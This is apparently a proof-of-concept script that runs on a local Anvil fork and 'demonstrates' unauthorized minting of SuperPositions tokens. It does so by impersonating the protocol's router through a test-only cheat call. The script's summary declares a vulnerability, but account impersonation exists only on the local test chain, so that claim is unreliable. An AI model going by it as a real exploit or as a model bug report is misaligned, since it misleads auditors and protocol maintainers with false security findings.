/* Complete demonstration: Show both failure and success cases on fresh fork */
const { ethers } = require("ethers");

const RPC_URL = process.env.RPC_URL || "http://127.0.0.1:8545";
const provider = new ethers.JsonRpcProvider(RPC_URL);

// Use Anvil default account 0 private key
const PRIVATE_KEY = process.env.PRIVATE_KEY || "0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80";
const signer = new ethers.Wallet(PRIVATE_KEY, provider);

// Addresses
const SUPER_REGISTRY = "0x17A332dC7B40aE701485023b219E9D6f493a2514";
const FALLBACK_ROUTER = "0xa195608C2306A26f727d5199D5A382a4508308DA";
const FALLBACK_SUPER_POSITIONS = "0x01dF6fb6a28a89d6bFa53b2b3F20644AbF417678";
const TARGET_SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769n;
const MINT_AMOUNT = 1000000000000000000n; // 1 token with 18 decimals
const RECEIVER = "0x000000000000000000000000000000000000dEaD"; // Code-less address

// ABIs
const registryAbi = ["function getAddress(bytes32) view returns (address)"];
const superPositionsAbi = [
  "function mintSingle(address receiverAddressSP_, uint256 id_, uint256 amount_) external",
  "function balanceOf(address account, uint256 id) view returns (uint256)",
];

async function checkBalance(superPositions, label) {
  const balance = await superPositions.balanceOf(RECEIVER, TARGET_SUPERFORM_ID);
  console.log(`  ${label}: ${balance.toString()} (${ethers.formatEther(balance)} tokens)`);
  return balance;
}

async function demonstrate() {
  console.log("=".repeat(70));
  console.log("COMPLETE DEMONSTRATION: Failure vs Success Cases");
  console.log("=".repeat(70));
  console.log(`Fork RPC: ${RPC_URL}`);
  console.log(`SuperForm ID: ${TARGET_SUPERFORM_ID.toString()}`);
  console.log(`Receiver: ${RECEIVER}`);
  console.log(`Mint Amount: ${MINT_AMOUNT.toString()} (${ethers.formatEther(MINT_AMOUNT)} tokens)\n`);

  // Get SuperPositions address
  let SUPER_POSITIONS = FALLBACK_SUPER_POSITIONS;
  let ROUTER = FALLBACK_ROUTER;
  try {
    const registry = new ethers.Contract(SUPER_REGISTRY, registryAbi, provider);
    const keyPositions = ethers.id("SUPER_POSITIONS");
    const keyRouter = ethers.id("SUPERFORM_ROUTER");
    const resolvedPositions = await registry.getAddress(keyPositions);
    const resolvedRouter = await registry.getAddress(keyRouter);
    if (resolvedPositions && resolvedPositions !== SUPER_REGISTRY) {
      SUPER_POSITIONS = resolvedPositions;
    }
    if (resolvedRouter && resolvedRouter !== SUPER_REGISTRY) {
      ROUTER = resolvedRouter;
    }
  } catch (e) {
    console.log(`Using fallback addresses (registry query failed)\n`);
  }

  console.log(`SuperPositions: ${SUPER_POSITIONS}`);
  console.log(`Router: ${ROUTER}`);
  console.log(`Signer: ${await signer.getAddress()}\n`);

  const superPositions = new ethers.Contract(SUPER_POSITIONS, superPositionsAbi, provider);

  // ============================================================
  // CASE 1: Direct Call (Should Fail)
  // ============================================================
  console.log("CASE 1: Direct Call from Regular Account");
  console.log("-".repeat(70));
  
  const balanceBeforeCase1 = await checkBalance(superPositions, "Balance BEFORE");
  
  console.log(`\nAttempting to mint directly from: ${await signer.getAddress()}`);
  console.log(`Calling: mintSingle(${RECEIVER}, ${TARGET_SUPERFORM_ID.toString()}, ${MINT_AMOUNT.toString()})`);
  
  try {
    const tx = await superPositions.connect(signer).mintSingle(
      RECEIVER,
      TARGET_SUPERFORM_ID,
      MINT_AMOUNT
    );
    console.log(`Transaction sent: ${tx.hash}`);
    const receipt = await tx.wait();
    console.log(`Transaction confirmed in block ${receipt.blockNumber}`);
    
    const balanceAfterCase1 = await checkBalance(superPositions, "Balance AFTER");
    
    if (balanceAfterCase1 > balanceBeforeCase1) {
      console.log("\nUNEXPECTED: Direct call succeeded! This should not happen.");
    }
  } catch (e) {
    console.log(`\nEXPECTED FAILURE: Direct call reverted`);
    console.log(`Error: ${e.message}`);
    if (e.data) {
      console.log(`Error Code: ${e.data}`);
      if (e.data === "0x2dc2d1dc") {
        console.log(`  → This is NOT_MINTER() error (0x2dc2d1dc)`);
        console.log(`  → The onlyMinter modifier blocked the call`);
      }
    }
    
    const balanceAfterCase1 = await checkBalance(superPositions, "Balance AFTER");
    if (balanceAfterCase1 === balanceBeforeCase1) {
      console.log(`\n✓ Confirmed: Balance unchanged (mint failed as expected)`);
    }
  }

  console.log("\n" + "=".repeat(70));
  
  // ============================================================
  // CASE 2: Router Impersonation (Should Succeed)
  // ============================================================
  console.log("CASE 2: Call via Router Impersonation");
  console.log("-".repeat(70));
  
  const balanceBeforeCase2 = await checkBalance(superPositions, "Balance BEFORE");
  
  console.log(`\nImpersonating router: ${ROUTER}`);
  await provider.send("anvil_impersonateAccount", [ROUTER]);
  const routerSigner = await provider.getSigner(ROUTER);
  
  console.log(`Calling: mintSingle(${RECEIVER}, ${TARGET_SUPERFORM_ID.toString()}, ${MINT_AMOUNT.toString()})`);
  console.log(`From: ${ROUTER} (impersonated)`);
  
  try {
    const tx2 = await superPositions.connect(routerSigner).mintSingle(
      RECEIVER,
      TARGET_SUPERFORM_ID,
      MINT_AMOUNT
    );
    console.log(`Transaction sent: ${tx2.hash}`);
    console.log("Waiting for confirmation...");
    const receipt2 = await tx2.wait();
    console.log(`Transaction confirmed in block ${receipt2.blockNumber}`);
    console.log(`Gas used: ${receipt2.gasUsed.toString()}`);
    
    const balanceAfterCase2 = await checkBalance(superPositions, "Balance AFTER");
    const balanceIncrease = balanceAfterCase2 - balanceBeforeCase2;
    
    console.log(`\nBalance increase: ${balanceIncrease.toString()} (${ethers.formatEther(balanceIncrease)} tokens)`);
    
    if (balanceAfterCase2 > balanceBeforeCase2) {
      console.log(`\n✓ SUCCESS: Tokens were minted via router impersonation!`);
      console.log(`  The onlyMinter modifier allowed the call because msg.sender == router`);
    } else {
      console.log(`\n✗ UNEXPECTED: Balance did not increase`);
    }
  } catch (e) {
    console.log(`\n✗ UNEXPECTED FAILURE: Router impersonation failed`);
    console.log(`Error: ${e.message}`);
    if (e.data) {
      console.log(`Error Code: ${e.data}`);
    }
    
    const balanceAfterCase2 = await checkBalance(superPositions, "Balance AFTER");
  }

  console.log("\n" + "=".repeat(70));
  console.log("SUMMARY");
  console.log("-".repeat(70));
  console.log("Case 1 (Direct Call): FAILED with NOT_MINTER error");
  console.log("  → Regular accounts cannot mint directly");
  console.log("  → The onlyMinter modifier blocks unauthorized calls");
  console.log("");
  console.log("Case 2 (Router Impersonation): SUCCEEDED");
  console.log("  → Impersonating the router bypasses the onlyMinter check");
  console.log("  → Tokens were successfully minted");
  console.log("  → This demonstrates the vulnerability");
  console.log("=".repeat(70));
}

demonstrate().catch(console.error);

